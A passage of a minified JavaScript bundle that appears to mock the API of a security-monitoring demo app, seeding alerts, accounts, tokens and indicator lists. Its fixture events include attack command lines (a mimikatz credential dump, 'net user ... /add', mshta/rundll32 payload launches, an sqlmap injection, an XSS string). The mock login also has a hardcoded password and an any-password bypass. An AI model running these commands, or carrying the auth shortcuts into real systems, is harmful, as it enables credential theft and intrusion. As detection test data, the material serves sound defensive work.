C:\\Users\\Public\\p.exe`)]}),u({ruleRef:`proc_creation_win_mshta_susp_execution`,events:[_(42,`C:\\Windows\\System32\\mshta.exe`,`mshta.exe C:\\Users\\Public\\invoice.png`)]}),u({ruleRef:`proc_creation_win_rundll32_susp_activity`,events:[_(41,`C:\\Windows\\System32\\rundll32.exe`,`rundll32.exe url.dll,FileProtocolHandler C:\\Users\\Public\\p.exe`)]}),u({ruleRef:`proc_creation_win_hktl_mimikatz_command_line`,events:[_(40,`C:\\Users\\Public\\m.exe`,`m.exe "privilege::debug" "sekurlsa::logonpasswords" exit`,te,`High`)]}),u({ruleRef:`proc_creation_win_net_user_add`,events:[_(39,`C:\\Windows\\System32\\net.exe`,`net user support2 P@ssw0rd! /add`)],status:`acknowledged`}),u({ruleRef:`proc_creation_win_conhost_legacy_option`,events:[_(38,`C:\\Windows\\System32\\conhost.exe`,`conhost.exe 0xffffffff -ForceV1`,te,`High`)]}),u({ruleRef:`centinela-ssh-bruteforce`,events:Array.from({length:11},(e,t)=>s.sshFailure(c(2880)+t*8e3,`bastion-01`,`root`,`192.0.2.200`)),status:`closed`,resolution:`true_positive`,groupKey:`source.ip=192.0.2.200,host.name=bastion-01`});let re=Array.from({length:5},(e,t)=>s.web({ts:c(4320)+t*3e3,host:`web-02`,ip:`10.20.9.5`,path:`/`,status:404,ua:`Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.example/book/nse.html)`}));u({ruleRef:`web_susp_useragents`,events:re,status:`closed`,resolution:`false_positive`,note:`Quarterly internal vulnerability scan.`,count:5}),u({ruleRef:`centinela-web-scanning-burst`,events:re,status:`closed`,resolution:`false_positive`,groupKey:`source.ip=10.20.9.5,host.name=web-02`}),u({ruleRef:`centinela-sudo-user-not-in-sudoers`,events:[s.auth({ts:c(5760),host:`db-01`,program:`sudo`,text:`intern : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/intern ; USER=root ; COMMAND=/usr/bin/apt install htop`,action:`sudo_not_in_sudoers`,outcome:`failure`,category:`iam`,user:`intern`})],status:`closed`,resolution:`benign`}),u({ruleRef:`web_sql_injection_in_access_logs`,events:[s.web({ts:c(7200),host:`web-02`,ip:`198.51.100.140`,path:`/products`,query:`id=1%20UNION%20SELECT%20version()`,status:500,ua:`sqlmap/1.7`})],status:`closed`,resolution:`true_positive`});for(let[e,t]of[[320,!1],[319,!1],[318,!0]])s.windowsLogon({ts:c(e),host:`WS-0187`,user:`soporte`,ip:`10.20.10.31`,success:t});s.syslogMessage({ts:c(240),host:`db-01`,pid:21450,command:`/usr/local/bin/backup.sh`,peer:`10.20.0.40`});for(let e of[150,149])s.fortigateVpnLoginFail({ts:c(e),host:`fw-01`,user:`soporte`,ip:`203.0.113.77`,peer:`10.20.0.1`});s.journaldSsh({ts:c(120),host:`app-01`,user:`mquispe`,ip:`10.20.0.10`,pid:4120}),s.sysmonLinuxProcess({ts:c(119),host:`app-01`,user:`inventario`,pid:4188,image:`/usr/bin/gzip`,commandLine:`gzip -9 /var/lib/inventario/export/stock.csv`,parentImage:`/usr/bin/bash`,parentCommandLine:`/bin/bash /opt/inventario/bin/export-stock`}),s.m365SigninFailure({ts:c(130),connector:`m365-andes`,user:`ana@example.org`,ip:`203.0.113.88`});let ie=c(pr),ae=ie+24*dr+ur;l.push({alert:{id:rr(ae,r),ruleId:`centinela-host-silent`,ruleTitle:`A host stopped sending events`,ruleType:`system`,level:`medium`,status:`new`,resolution:null,note:null,dedupKey:`centinela-host-silent|${fr}`,groupKey:fr,host:fr,techniques:[`T1685`],tactics:[`defense-impairment`],entities:{ips:[],users:[],hosts:[fr]},firstSeen:new Date(ie).toISOString(),lastSeen:new Date(ae).toISOString(),count:1,author:`Ámbar`,ruleUrl:null,license:`AGPL-3.0-only`,createdAt:new Date(ae).toISOString(),updatedAt:new Date(ae).toISOString()},eventIds:[]});let v=[...s.events].sort(Nr),oe=l.sort((e,t)=>Pr(e.alert,t.alert));return{attack:i,events:v,alerts:oe.map(e=>e.alert),alertEvents:new Map(oe.map(e=>[e.alert.id,e.eventIds])),rules:a.sort(Fr),ruleSources:o}}function Nr(e,t){return t.ts.localeCompare(e.ts)||t.id.localeCompare(e.id)}function Pr(e,t){return t.lastSeen.localeCompare(e.lastSeen)||t.id.localeCompare(e.id)}function Fr(e,t){return _[t.level]-_[e.level]||e.title.localeCompare(t.title)||e.id.localeCompare(t.id)}function E(e,t,n,r){let i={type:`about:blank`,title:t,status:e,...n?{detail:n}:{},...r?{errors:r}:{}};return b.json(i,{status:e,headers:{"Content-Type":`application/problem+json`}})}function D(e){return E(400,`Bad Request`,`The request is invalid.`,e.issues.map(e=>({path:e.path.join(`.`),message:e.message})))}function O(e){let t=new URL(e.url).searchParams,n={};for(let e of new Set(t.keys())){let r=t.getAll(e);n[e]=r.length>1?r:r[0]??``}return n}async function k(e){try{return await e.json()}catch{return}}var A=`admin`,Ir=`centinela-dev`,Lr=`000000`,Rr={admin:A,analyst:`ana.torres`,viewer:`luis.vega`},zr=`mock-csrf-token`,Br=6e4,j=1440*Br,Vr=10,Hr={analyst:`PATCH /api/alerts/:id.POST /api/alerts/bulk.POST /api/cases.PATCH /api/cases/:id.POST /api/cases/:id/alerts.POST /api/cases/:id/alerts/remove.POST /api/cases/:id/comments.POST /api/cases/:id/close.POST /api/cases/:id/reopen.GET /api/cases/:id/evidence.POST /api/cases/:id/tasks.PATCH /api/cases/:id/tasks/:taskId.POST /api/cases/:id/runs.POST /api/cases/:id/runs/:runId/approve.POST /api/cases/:id/runs/:runId/reject.POST /api/searches.DELETE /api/searches/:id.GET /api/events/export.POST /api/ingest/upload.POST /api/archive/restore.POST /api/archive/release.GET /api/rules/new.POST /api/rules/check.POST /api/rules/try.POST /api/rules.PATCH /api/rules/:id.PUT /api/rules/:id.DELETE /api/rules/:id.POST /api/rules/:id/hunt.POST /api/rules/:id/hunt/stop.POST /api/exceptions.POST /api/exceptions/reach.PATCH /api/exceptions/:id.POST /api/exceptions/:id/end.PATCH /api/entities/:kind/:name.GET /api/inventory.POST /api/inventory.POST /api/indicators/lists.PATCH /api/indicators/lists/:id.DELETE /api/indicators/lists/:id.POST /api/indicators/lists/:id/file`.split(`.`),admin:[`GET /api/accounts`,`POST /api/accounts`,`PATCH /api/accounts/:id`,`POST /api/accounts/:id/password`,`POST /api/accounts/:id/second-factor/off`,`GET /api/tokens`,`POST /api/tokens`,`POST /api/tokens/:id/revoke`,`GET /api/audit`,`POST /api/hosts`,`PATCH /api/hosts/:name`,`POST /api/connectors`,`PATCH /api/connectors/:id`,`DELETE /api/connectors/:id`,`POST /api/connectors/:id/test`,`POST /api/destinations`,`PATCH /api/destinations/:id`,`DELETE /api/destinations/:id`,`POST /api/destinations/:id/test`,`POST /api/actions`,`PATCH /api/actions/:id`,`DELETE /api/actions/:id`,`POST /api/actions/:id/test`]},Ur=e=>`01930f6e-8a4b-7c2d-9e1f-acc0${e.toString(16).padStart(8,`0`)}`;function Wr(e){return Array.from({length:4},(t,n)=>((e*7919+n*104729+4e4)%1048576).toString(32).padStart(4,`x`).slice(-4)).join(`-`)}function Gr(e,t){return{account:{id:Ur(e),name:``,role:`analyst`,origin:`dashboard`,secondFactor:!1,temporaryUntil:null,createdAt:new Date(Date.now()-30*j).toISOString(),createdBy:A,lastSignInAt:null,disabledAt:null,...t},password:Ir,codes:t.secondFactor?[Wr(1),Wr(2),Wr(3)]:[]}}function Kr(){let e=e=>new Date(Date.now()-e).toISOString();return{signedIn:Ur(1),secondFactorFor:[],anyPassword:!1,made:10,people:[Gr(1,{username:A,role:`admin`,origin:`configuration`,createdBy:null,createdAt:e(40*j),lastSignInAt:e(5*Br)}),Gr(2,{username:Rr.analyst,name:`Ana Torres`,secondFactor:!0,lastSignInAt:e(130*Br)}),Gr(3,{username:Rr.viewer,name:`Luis Vega`,role:`viewer`,lastSignInAt:e(3*j)}),Gr(4,{username:`marta.rios`,name:`Marta Ríos`,createdAt:e(2*j),temporaryUntil:new Date(Date.now()+5*j).toISOString()}),Gr(5,{username:`night.shift`,name:jr(`Contractor`,T.script),disabledAt:e(9*j),lastSignInAt:e(12*j)})]}}var M=Kr();function qr(){M.anyPassword=!0}var Jr=(e,t)=>e.toLowerCase()===t.toLowerCase(),Yr=e=>M.people.find(({account:t})=>Jr(t.username,e)),Xr=()=>M.people.find(({account:e})=>e.id===M.signedIn);function Zr({account:e,codes:t}){let n=M.secondFactorFor.includes(e.role);return{id:e.id,username:e.username,name:e.name,role:e.role,origin:e.origin,secondFactor:e.secondFactor,secondFactorRequired:n,recoveryCodes:t.length,pending:e.temporaryUntil===null?n&&!e.secondFactor?`second-factor`:null:`password`,expiresAt:new Date(Date.now()+720*Br).toISOString()}}function Qr(){let e=Xr();return e===void 0?null:Zr(e)}var $r=(e=!1)=>M.people.map(({account:e})=>e).filter(t=>e||t.disabledAt===null&&t.role!==`viewer`).map(({id:e,username:t,name:n})=>({id:e,username:t,name:n})),N=()=>Xr()!==void 0,P=()=>Xr()?.account.username??`admin`,ei=()=>E(401,`Unauthorized`,`Sign in to continue`),F=(e,t,n)=>E(e,`Refused`,n,[{path:t,message:n}]),I=e=>E(409,`Conflict`,`The account cannot be changed so`,[{path:e,message:e}]),ti=y.all(`/api/*`,({request:e})=>{let t=Xr();if(t===void 0)return;let n=new URL(e.url),{pending:r}=Zr(t);if(r!==null&&!n.pathname.startsWith(`/api/auth/`))return F(403,r,`the account cannot do anything else yet`);for(let r of[`analyst`,`admin`])if(!Xe(t.account.role,r))for(let t of Hr[r]){let[i,a=``]=t.split(` `);if(i===e.method&&Ct(n,a).matches)return F(403,`role`,`needs ${r}`)}});function ni(e,{account:t},n){let r=e=>F(400,e,`Choose another password`);return e.length<12?r(`too-short`):e===n?r(`same`):e.toLowerCase().includes(t.username.toLowerCase())?r(`has-username`):new Set(e).size<5?r(`repeated`):void 0}function ri(e){async function t(e,t,n){let r=Xr();if(r===void 0)return ei();let i=t.safeParse(await k(e));return i.success?n(r,i.data):D(i.error)}let n=(e,t)=>M.anyPassword||t===e.password,r=()=>F(403,`password-wrong`,`That is not your password`),i=(t,n)=>e({actor:P(),action:t,target:n?.id??null,details:n?{username:n.username}:{}}),a=(e,t)=>{let n=t.replace(/[\s-]/g,``);if(/^\d{6}$/.test(n))return n!==Lr;let r=e.codes.filter(e=>e!==t.trim().toLowerCase()),i=r.length<e.codes.length;return e.codes=r,i},o=e=>(M.made+=Vr,e.codes=Array.from({length:Vr},(e,t)=>Wr(M.made+t)),{codes:e.codes}),s=(e,t)=>{if(!N())return ei();let n=M.people.find(({account:t})=>t.id===e.id);return n===void 0?E(404,`Not Found`,`Account not found`):t(n)},c=e=>(M.made+=1,e.password=Wr(M.made*31),e.account.temporaryUntil=new Date(Date.now()+7*j).toISOString(),e.password);return[y.get(`/api/auth/me`,()=>{let e=Xr();return e===void 0?ei():b.json(Zr(e))}),y.post(`/api/auth/login`,async({request:t})=>{let r=Be.safeParse(await k(t));if(!r.success)return D(r.error);let{username:o,password:s,code:c}=r.data,l=t=>e({actor:o,action:`auth.login_failed`,target:null,details:t===void 0?{}:{reason:t}}),u=Yr(o)??(M.anyPassword?Yr(`admin`):void 0);if(!u||u.account.disabledAt!==null||!n(u,s))return l(),E(401,`Unauthorized`,`Wrong user name or password`);let{account:d}=u;if(d.temporaryUntil!==null&&Date.parse(d.temporaryUntil)<Date.now())return l(`temporary-expired`),F(401,`temporary-expired`,`The temporary password has expired`);if(d.secondFactor&&!M.anyPassword){if(c===void 0)return F(401,`code-needed`,`A code is needed`);if(!a(u,c))return l(`code-wrong`),F(401,`code-wrong`,`The code is not right`)}return M.signedIn=d.id,d.lastSignInAt=new Date().toISOString(),i(`auth.login`),document.cookie=`${Oe}=${zr}; Path=/; Secure; SameSite=Strict`,b.json(Zr(u))}),y.post(`/api/auth/logout`,()=>N()?(i(`auth.logout`),M.signedIn=null,new b(null,{status:204})):ei()),y.post(`/api/auth/password`,({request:e})=>t(e,Re,(e,{current:t,password:a})=>e.account.origin===`configuration`?I(`configuration`):n(e,t)?ni(a,e,t)||(e.password=a,e.account.temporaryUntil=null,i(`auth.password`),b.json(Zr(e))):r())),y.post(`/api/auth/second-factor/draft`,({request:e})=>t(e,Pe,(e,{password:t})=>{if(!n(e,t))return r();let i=`JBSWY3DPEHPK3PXPJBSWY3DPEHPK3PXP`,a=`Ambar:${encodeURIComponent(e.account.username)}`,o=new URLSearchParams({secret:i,issuer:`Ambar`}).toString(),s={secret:i.replace(/(.{4})(?=.)/g,`$1 `),uri:`otpauth://totp/${a}?${o.replaceAll(`+`,`%20`)}`,draft:`draft-of-${e.account.id}`};return b.json(s)})),y.post(`/api/auth/second-factor`,({request:e})=>t(e,je,(e,{draft:t,code:n})=>{let r=n.replace(/[\s-]/g,``),a=/^\d{6}$/.test(r)&&r!==`000000`;return t!==`draft-of-${e.account.id}`||!a?F(400,`code-wrong`,`The code is not right`):(e.account.secondFactor=!0,i(`auth.second_factor_on`),b.json(o(e)))})),y.post(`/api/auth/second-factor/off`,({request:e})=>t(e,_t,(e,{password:t,code:o})=>M.secondFactorFor.includes(e.account.role)?I(`second-factor-required`):n(e,t)?a(e,o)?(e.account.secondFactor=!1,e.codes=[],i(`auth.second_factor_off`),new b(null,{status:204})):F(403,`code-wrong`,`The code is not right`):r())),y.post(`/api/auth/recovery-codes`,({request:e})=>t(e,Pe,(e,{password:t})=>n(e,t)?(i(`auth.recovery_codes`),b.json(o(e))):r())),y.get(`/api/accounts`,()=>{if(!N())return ei();let e=M.people.map(({account:e})=>e);return b.json({items:e.toSorted((e,t)=>Number(e.disabledAt!==null)-Number(t.disabledAt!==null)||e.username.localeCompare(t.username,`en`))})}),y.post(`/api/accounts`,async({request:e})=>{if(!N())return ei();let t=ct.safeParse(await k(e));if(!t.success)return D(t.error);if(Yr(t.data.username))return I(`username-taken`);M.made+=1;let n=Gr(M.made,{...t.data,createdAt:new Date().toISOString(),createdBy:P()}),r=c(n);return M.people.push(n),i(`account.create`,n.account),b.json({account:n.account,temporaryPassword:r},{status:201})}),y.patch(`/api/accounts/:id`,async({params:e,request:t})=>{let n=He.safeParse(await k(t));if(!n.success)return D(n.error);let{name:r,role:a,disabled:o}=n.data;return s(e,({account:e})=>{if(a!==void 0||o!==void 0){if(e.id===M.signedIn)return I(`own-account`);if(e.origin===`configuration`)return I(`configuration`)}return r!==void 0&&(e.name=r),a!==void 0&&(e.role=a),o!==void 0&&(e.disabledAt=o?new Date().toISOString():null),i(`account.update`,e),b.json(e)})}),y.post(`/api/accounts/:id/password`,({params:e})=>s(e,e=>{if(e.account.id===M.signedIn)return I(`own-account`);if(e.account.origin===`configuration`)return I(`configuration`);let t=c(e);return i(`account.password`,e.account),b.json({account:e.account,temporaryPassword:t})})),y.post(`/api/accounts/:id/second-factor/off`,({params:e})=>s(e,e=>e.account.id===M.signedIn?I(`own-account`):(e.account.secondFactor=!1,e.codes=[],i(`account.second_factor_off`,e.account),b.json(e.account))))]}function ii(e,t){return e.toString(16).padStart(t,`0`)}function ai(e){return`01930f6e-8a4b-7c2d-9e1f-${ii(e,12)}`}function oi(){let e=e=>new Date(Date.now()-e*6e4).toISOString();return{nextId:100,tokens:[{id:ai(1),label:`web-01 log shipper`,prefix:`cnt_Q2VudGlu`,sources:[`nginx_access`,`linux_auth`],hosts:[`web-01`],createdAt:e(4320),lastUsedAt:e(2),revokedAt:null},{id:ai(2),label:`old bastion agent`,prefix:`cnt_b2xkYWdl`,sources:[],hosts:[],createdAt:e(43200),lastUsedAt:e(14400),revokedAt:e(10080)}],audit:[{id:ai(10),at:e(5),actor:A,action:`auth.login`,target:null,ip:`192.0.2.10`,details:{}},{id:ai(11),at:e(60),actor:`<script>alert(1)<\/script>`,action:`auth.login_failed`,target:null,ip:`203.0.113.66`,details:{}}]}}var L=oi(),si=()=>E(401,`Unauthorized`,`Sign in to continue`),R=e=>{L.nextId+=1,L.audit.unshift({...e,id:ai(L.nextId),at:new Date().toISOString(),ip:`127.0.0.1`})};function ci(e){L.nextId+=1;let t=`cnt_mock${ii(L.nextId,39)}`,n={id:ai(L.nextId),label:e.label,prefix:t.slice(0,12),sources:e.sources,hosts:e.hosts,createdAt:new Date().toISOString(),lastUsedAt:null,revokedAt:null};return L.tokens.unshift(n),R({actor:P(),action:`token.create`,target:n.id,details:{label:n.label,sources:n.sources,hosts:n.hosts}}),{token:n,secret:t}}function li(){return[...ri(R),y.get(`/api/tokens`,()=>N()?b.json({items:L.tokens}):si()),y.post(`/api/tokens`,async({request:e})=>{if(!N())return si();let t=dt.safeParse(await k(e));return t.success?b.json(ci(t.data),{status:201}):D(t.error)}),y.post(`/api/tokens/:id/revoke`,({params:e})=>{if(!N())return si();let t=L.tokens.find(t=>t.id===e.id);return t?(t.revokedAt||(t.revokedAt=new Date().toISOString(),R({actor:P(),action:`token.revoke`,target:t.id,details:{label:t.label}})),b.json(t)):E(404,`Not Found`,`Token not found`)}),y.get(`/api/audit`,({request:e})=>{if(!N())return si();let t=new URL(e.url).searchParams.get(`action`),n=t?t.split(`,`):void 0,r=L.audit.filter(e=>!n||n.includes(e.action));return b.json({items:r,nextCursor:null})})]}var ui=864e5,di={from:70,to:41},fi=e=>new Date(Date.now()-e*ui).toISOString().slice(0,10),z={enabled:!0,problem:null,days:Array.from({length:di.from-di.to+1},(e,t)=>{let n=41200+t*7919%9e3;return{day:fi(di.from-t),events:n,bytes:n*62,storedBytes:n*1100,state:`archived`,until:null,problem:null}})},pi=({from:e=``,to:t=`9`})=>({day:n})=>n>=e&&n<=t;function mi(e,t){let n=pi(e);return z={...z,days:z.days.map(e=>n(e)?t(e):e)},z.days.filter(n).length}var hi=e=>b.json({...z,days:z.days.filter(pi(e))});function gi(){let e=z.days.filter(({state:e})=>e===`waiting`).at(-1)?.day;mi({},t=>t.day===e?{...t,state:`restored`}:t.state===`restored`&&Date.parse(t.until??``)<=Date.now()?{...t,state:`archived`,until:null}:t)}function _i(){return[y.get(`/api/archive`,({request:e})=>{let t=We.safeParse(O(e));if(!t.success)return D(t.error);let n=hi(t.data);return gi(),n}),y.post(`/api/archive/restore`,async({request:e})=>{let t=ot.safeParse(await k(e));if(!t.success)return D(t.error);let{keepDays:n,...r}=t.data;if(!z.enabled)return E(409,`Conflict`,`The server keeps no archive`);let i=new Date(Date.now()+n*ui).toISOString(),a=mi(r,e=>({...e,state:e.state===`restored`?`restored`:`waiting`,until:i,problem:null}));return a===0?E(404,`Not Found`,`No day of that range is in the archive`):(R({actor:P(),action:`events.restore`,target:null,details:{...r,days:a,keepDays:n}}),new b(hi(r).body,{status:202,headers:{"content-type":`application/json`}}))}),y.post(`/api/archive/release`,async({request:e})=>{let t=tt.safeParse(await k(e));if(!t.success)return D(t.error);let n=new Date().toISOString(),r=z.days.filter(pi(t.data)).filter(({state:e})=>e!==`archived`);return mi(t.data,e=>e.state===`restored`?{...e,until:n}:{...e,state:`archived`,until:null,problem:null}),r.length>0&&R({actor:P(),action:`events.release`,target:null,details:{...t.data,days:r.length}}),hi(t.data)})]}var vi=new Set([`clamav`,`guacamole`,`vsftpd`]),yi=({logsource:e,supported:t})=>t&&e?.service!==void 0&&vi.has(e.service),bi=e=>({product:`windows`,category:e}),xi=e=>({product:`linux`,service:e}),Si={rules:{enabled:3088,waiting:2540},techniques:{withRules:388,seen:214},feeds:[{feed:`windows_sysmon`,rules:2196,waiting:2196,techniques:151,arrives:!1,machines:{sending:0,without:2},missing:[{logsource:bi(`process_creation`),rules:1368},{logsource:bi(`registry_set`),rules:222}]},{feed:`windows_security`,rules:1537,waiting:1368,techniques:96,arrives:!0,machines:{sending:2,without:0},missing:[{logsource:bi(`process_creation`),rules:1368}]},{feed:`windows_powershell`,rules:169,waiting:169,techniques:1,arrives:!1,machines:{sending:0,without:2},missing:[{logsource:bi(`ps_script`),rules:169}]},{feed:`linux_sysmon`,rules:180,waiting:164,techniques:14,arrives:!1,machines:{sending:0,without:5},missing:[{logsource:{product:`linux`,category:`process_creation`},rules:143}]},{feed:`fortigate`,rules:83,waiting:83,techniques:9,arrives:!1,machines:{sending:0,without:0},missing:[{logsource:{category:`proxy`},rules:55}]},{feed:`m365`,rules:9,waiting:9,techniques:0,arrives:!1,machines:{sending:0,without:0},missing:[{logsource:{product:`m365`,service:`audit`},rules:9}]},{feed:`windows_channels`,rules:212,waiting:6,techniques:0,arrives:!0,machines:{sending:2,without:0},missing:[`applocker`,`dns-server`,`ldap`,`openssh`].map((e,t)=>({logsource:{product:`windows`,service:e},rules:t<2?2:1}))},{feed:`linux_logs`,rules:36,waiting:3,techniques:0,arrives:!0,machines:{sending:5,without:0},missing:[...vi].map(e=>({logsource:xi(e),rules:1}))},{feed:`web_access`,rules:91,waiting:0,techniques:0,arrives:!0,machines:{sending:1,without:0},missing:[]}],unknown:0},Ci=864e5,B=e=>new Date(Date.now()+e*Ci).toISOString(),wi=e=>`01a1c0de-0000-7000-8000-${e.toString(16).padStart(12,`0`)}`,Ti,Ei=10,Di=(e,t,n=null)=>({kind:e,value:t,note:n,link:n===null?null:`https://lists.example/${encodeURIComponent(t)}`,addedAt:B(-3),expiresAt:null});function Oi(e){let t=t=>e.filter(e=>e.kind===t).length;return{address:t(`address`),domain:t(`domain`),file:t(`file`),expired:0}}var ki=(e,t,n,r)=>({has:n,list:{id:wi(e),name:t,origin:null,terms:null,enabled:!0,days:null,goodUntil:null,counts:Oi(n),createdBy:A,createdAt:B(-40),broughtBy:A,broughtAt:B(-3),matches:0,lastMatchAt:null,lookBack:{state:`done`,from:B(-30),to:B(-3),doneFrom:B(-30),events:41212,found:0},...r}}),Ai=()=>[ki(1,`Bots que prueban contraseñas`,[Di(`address`,`203.0.113.0/24`,jr(`Botnet Sirena`,`<b>vieja</b>`)),Di(`address`,`198.51.100.77`,`Escáner`),Di(`domain`,`pagos-seguros.example`,`Phishing`),Di(`file`,`44d88612fea8a8f36de82e1278abb02f`)],{origin:`https://lists.example/bots`,terms:`CC0`,days:7,goodUntil:B(4),matches:212,lastMatchAt:B(-.01)}),ki(2,`Lista del año pasado`,[Di(`domain`,`viejo.example`)],{days:30,broughtAt:B(-50),goodUntil:B(-20)}),ki(3,`De un foro`,[Di(`address`,`192.0.2.10`)],{matches:1e4,lastMatchAt:B(-.5),lookBack:{state:`too-many`,from:B(-30),to:B(-1),doneFrom:B(-2),events:90111,found:1e4}})],ji=()=>Ti??=Ai(),Mi=(e,t)=>t.endsWith(`.0/24`)&&e.startsWith(t.slice(0,-4));function Ni(e){return[...new Set(e)].flatMap(e=>ji().filter(({list:e})=>e.enabled&&(e.goodUntil??B(1))>B(0)).flatMap(({list:{id:t,name:n},has:r})=>r.filter(({kind:t,value:n})=>t===`address`&&(n===e||Mi(e,n))).map(r=>({...r,seen:e,list:{id:t,name:n}}))))}function Pi(e){let t=new Map,n=new Map;return e.split(`
`).forEach((e,r)=>{let[i=``,...a]=e.trim().split(/[\s,;]+/);if(i===``||i.startsWith(`#`))return;let o=/^[0-9a-f]{32}(?:[0-9a-f]{8}|[0-9a-f]{32})?$/i.test(i)?`file`:/^\d+\.\d+\.\d+\.\d+(?:\/\d+)?$/.test(i)?`address`:/^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/i.test(i)?`domain`:void 0,s=i.includes(`://`)?`url`:o===void 0?`unknown`:/^(?:10|127|192\.168)\./.test(i)?`not-public`:/\/[0-7]$/.test(i)?`wide`:void 0;if(o!==void 0&&s===void 0){t.set(`${o} ${i}`,Di(o,i.toLowerCase(),a.join(` `)||null));return}let c=n.get(s??`unknown`)??{code:s??`unknown`,lines:0,examples:[]};c.lines+=1,c.examples.length<5&&c.examples.push({line:r+1,value:i}),n.set(c.code,c)}),{has:[...t.values()],problems:[...n.values()]}}function Fi(){let e=e=>{let t=v.safeParse(e);return t.success?ji().find(({list:e})=>e.id===t.data.id):void 0},t=()=>E(404,`There is no such list`),n=(e,t)=>ji().some(n=>n!==t&&n.list.name.toLowerCase()===e.toLowerCase());return[y.get(`/api/indicators/lists`,()=>b.json({items:ji().map(({list:e})=>e).sort((e,t)=>e.name.localeCompare(t.name))})),y.post(`/api/indicators/lists`,async({request:e})=>{let t=f.safeParse(await k(e));if(!t.success)return D(t.error);if(n(t.data.name))return E(409,`Another list has that name`);Ei+=1;let r=ki(Ei,t.data.name,[],{...t.data,createdAt:B(0),broughtAt:B(0),lookBack:null});return ji().push(r),R({actor:P(),action:`indicators.create`,target:r.list.name,details:{id:r.list.id}}),b.json(r.list,{status:201})}),y.patch(`/api/indicators/lists/:id`,async({params:r,request:i})=>{let a=e(r);if(a===void 0)return t();let o=l.safeParse(await k(i));if(!o.success)return D(o.error);if(o.data.name!==void 0&&n(o.data.name,a))return E(409,`Another list has that name`);let s=Object.fromEntries(Object.entries(o.data).filter(([,e])=>e!==void 0));return a.list={...a.list,...s},R({actor:P(),action:`indicators.update`,target:a.list.name,details:{id:a.list.id,...s}}),b.json(a.list)}),y.delete(`/api/indicators/lists/:id`,({params:n})=>{let r=e(n);return r===void 0?t():(Ti=ji().filter(e=>e!==r),R({actor:P(),action:`indicators.delete`,target:r.list.name,details:{id:r.list.id}}),new b(null,{status:204}))}),y.post(`/api/indicators/lists/:id/file`,async({params:n,request:r})=>{let i=e(n);if(i===void 0)return t();let a=mt.safeParse(O(r));if(!a.success)return D(a.error);let{has:o,problems:s}=Pi(await r.text()),c=new Set(i.has.map(({kind:e,value:t})=>`${e} ${t}`)),l=new Set(o.map(({kind:e,value:t})=>`${e} ${t}`)),u=a.data.mode===`add`?i.has.filter(({kind:e,value:t})=>!l.has(`${e} ${t}`)):[],{expired:d,...f}=Oi(o),p=a.data.apply===`true`&&o.length>0,m={found:f,added:[...l].filter(e=>!c.has(e)).length,removed:a.data.mode===`add`?0:[...c].filter(e=>!l.has(e)).length,problems:s,applied:p};return p&&(i.has=[...u,...o],i.list={...i.list,counts:Oi(i.has),broughtAt:B(0),goodUntil:i.list.days===null?null:B(i.list.days),lookBack:{state:`done`,from:B(-30),to:B(0),doneFrom:B(-30),events:41212,found:0}},R({actor:P(),action:`indicators.import`,target:i.list.name,details:{id:i.list.id,added:m.added}})),b.json(m)}),y.get(`/api/indicators/lists/:id/indicators`,({params:n,request:r})=>{let i=e(n);if(i===void 0)return t();let a=qe.safeParse(O(r));if(!a.success)return D(a.error);let{q:o=``,kind:s,offset:c,limit:l}=a.data,u=i.has.filter(e=>e.value.startsWith(o.toLowerCase())&&(s===void 0||e.kind===s));return b.json({items:u.slice(c,c+l),total:u.length})})]}var Ii=864e5,V=new Map([[`host db-01`,{name:`db-01`,importance:`critical`,owner:`Lucía Rojas`,note:jr(`Clientes y ventas`,T.img)}],[`host web-02`,{name:`web-02`,importance:`low`,owner:null,note:null}],[`user deploy`,{name:`deploy`,importance:`high`,owner:`Sistemas`,note:null}]]),Li={name:`Ámbar (demo)`,url:null,builtAt:null},Ri=[[`203.0.113.`,`NL`],[`198.51.100.`,`DE`],[`192.0.2.`,`US`]];function zi(e){let t=Ri.find(([t])=>e.startsWith(t))?.[1]??null;return t===null?{network:/^(?:10|192\.168)\./.test(e)?`private`:`public`,country:null}:{network:`public`,country:t}}var H=(e,t)=>`${e} ${t.toLowerCase()}`;function Bi({host:e,entities:t}){return[...(e===null?t.hosts:[e,...t.hosts]).map(e=>({kind:`host`,name:e})),...t.users.filter(e=>!vt(e)).map(e=>({kind:`user`,name:e})),...t.ips.map(e=>({kind:`address`,name:e}))]}var Vi=(e,t)=>Fe.find(({days:n})=>t-Date.parse(e.lastSeen)<=n*Ii)?.share??0;function Hi(e,t,n,r){let i=H(t,n);return e.alerts.filter(e=>e.status!==`closed`&&Vi(e,r)>0&&Bi(e).some(e=>H(e.kind,e.name)===i))}function Ui(e,t){let n=new Map;for(let r of e){let e=ft[r.level]*Vi(r,t),i=n.get(r.ruleId),a=i===void 0||e>i.points;n.set(r.ruleId,{ruleId:r.ruleId,ruleTitle:a?r.ruleTitle:i.ruleTitle,level:a?r.level:i.level,points:a?e:i.points,alerts:(i?.alerts??0)+1,lastSeen:i&&i.lastSeen>r.lastSeen?i.lastSeen:r.lastSeen})}return[...n.values()].sort((e,t)=>t.points-e.points)}var Wi=({outcome:e,source:t})=>e===`success`&&t!==`nginx_access`;function Gi(e,t,n){let r=H(t,n),i=e.events.filter(e=>t===`host`?H(`host`,e.host)===r:t===`user`&&e.user!==void 0&&Wi(e)&&H(`user`,e.user)===r).map(e=>e.ts).sort(),[a,o]=[i[0],i.at(-1)];return a===void 0||o===void 0?null:{first:a,last:o}}function Ki(e,t,n,r=Date.now()){let i=Hi(e,t,n,r),a=Ui(i,r),o=V.get(H(t,n)),s=Gi(e,t,n),c=o?.importance??`normal`,l=a.reduce((e,{points:t})=>e+t,0),u=Math.round(l*Ze[c]);return{kind:t,name:o?.name??n,importance:c,owner:o?.owner??null,note:o?.note??null,stated:o!==void 0,knownSince:s?.first??null,lastSeenAt:s?.last??null,isNew:n===`backup2`,points:u,risk:Me(u),openAlerts:i.length,lastAlertAt:i.map(({lastSeen:e})=>e).sort().at(-1)??null,topRule:a[0]?.ruleTitle??null,address:t===`address`?zi(n):null}}function qi(e,t){let n=[...new Map(Bi(t).map(e=>[H(e.kind,e.name),e])).values()].map(({kind:t,name:n})=>Ki(e,t,n));return{about:n,countries:n.some(({address:e})=>e?.country)?Li:null}}function Ji(e,t){let n=new Map,r=e=>{n.has(e.toLowerCase())||n.set(e.toLowerCase(),e)};for(let[e,{name:n}]of V)e.startsWith(`${t} `)&&r(n);for(let n of e.events)t===`host`&&r(n.host),t===`user`&&n.user&&Wi(n)&&r(n.user);for(let n of e.alerts)for(let e of 